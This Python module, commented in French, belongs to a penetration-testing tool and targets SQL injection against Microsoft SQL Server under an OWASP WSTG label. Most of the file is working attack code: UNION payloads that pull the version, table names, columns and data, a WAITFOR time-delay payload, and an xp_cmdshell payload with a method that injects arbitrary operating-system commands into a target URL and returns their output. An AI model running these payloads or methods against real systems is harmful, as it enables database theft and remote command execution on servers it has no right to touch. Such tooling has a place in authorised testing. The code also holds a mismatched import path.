# modules/inpv/inpv_05_mssql.py
"""
WSTG-INPV-05.3: Testing for SQL Injection (MSSQL)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

from typing import List, Dict, Optional
from modules.ipnv.inpv_05 import WSTG_INPV_05
from modules.base import Vulnerability, Severity

class WSTG_INPV_05_MSSQL(WSTG_INPV_05):
    """
    Module de test pour les injections SQL MSSQL
    """
    
    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "SQL Injection (MSSQL)"
        self.wstg_id = "WSTG-INPV-05.3"
        self.db_type = 'mssql'
        
        # Payloads spécifiques MSSQL
        self.mssql_payloads = {
            'version': "' UNION SELECT @@version--",
            'tables': "' UNION SELECT name FROM sysobjects WHERE xtype='U'--",
            'columns': "' UNION SELECT name FROM syscolumns WHERE id=OBJECT_ID('{}')--",
            'data': "' UNION SELECT {} FROM {}--",
            'error': "'; WAITFOR DELAY '00:00:05'--",
            'xp_cmdshell': "'; EXEC xp_cmdshell '{}'--"
        }
        
    async def exploit(self) -> List[Vulnerability]:
        """
        Exploitation spécifique MSSQL
        """
        self.logger.info(f"[EXPLOIT] SQL Injection MSSQL sur {self.target}")
        
        confirmed = []
        
        for vuln in self.vulnerabilities:
            # Extraire la version
            version = await self._extract_mssql_version(vuln)
            if version:
                vuln.extracted_version = version
                vuln.confirmed = True
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)
        
        return confirmed
    
    async def _extract_mssql_version(self, vuln: Vulnerability) -> Optional[str]:
        """
        Extrait la version MSSQL
        """
        url = vuln.url
        param = vuln.parameter
        
        payload = self.mssql_payloads['version']
        test_url = self._build_url(url, param, payload)
        
        try:
            response, status, headers = await self.http.get(test_url)
            
            # Chercher la version dans la réponse
            import re
            version_match = re.search(r'Microsoft SQL Server (\d+\.\d+\.\d+)', response)
            if version_match:
                return version_match.group(1)
                
        except Exception as e:
            self.logger.debug(f"Erreur extraction version: {e}")
        
        return None
    
    async def _test_xp_cmdshell(self, vuln: Vulnerability, command: str) -> Optional[str]:
        """
        Teste l'exécution de commandes via xp_cmdshell
        """
        url = vuln.url
        param = vuln.parameter
        
        payload = self.mssql_payloads['xp_cmdshell'].format(command)
        test_url = self._build_url(url, param, payload)
        
        try:
            response, status, headers = await self.http.get(test_url)
            return response[:500] if len(response) > 0 else None
        except:
            return None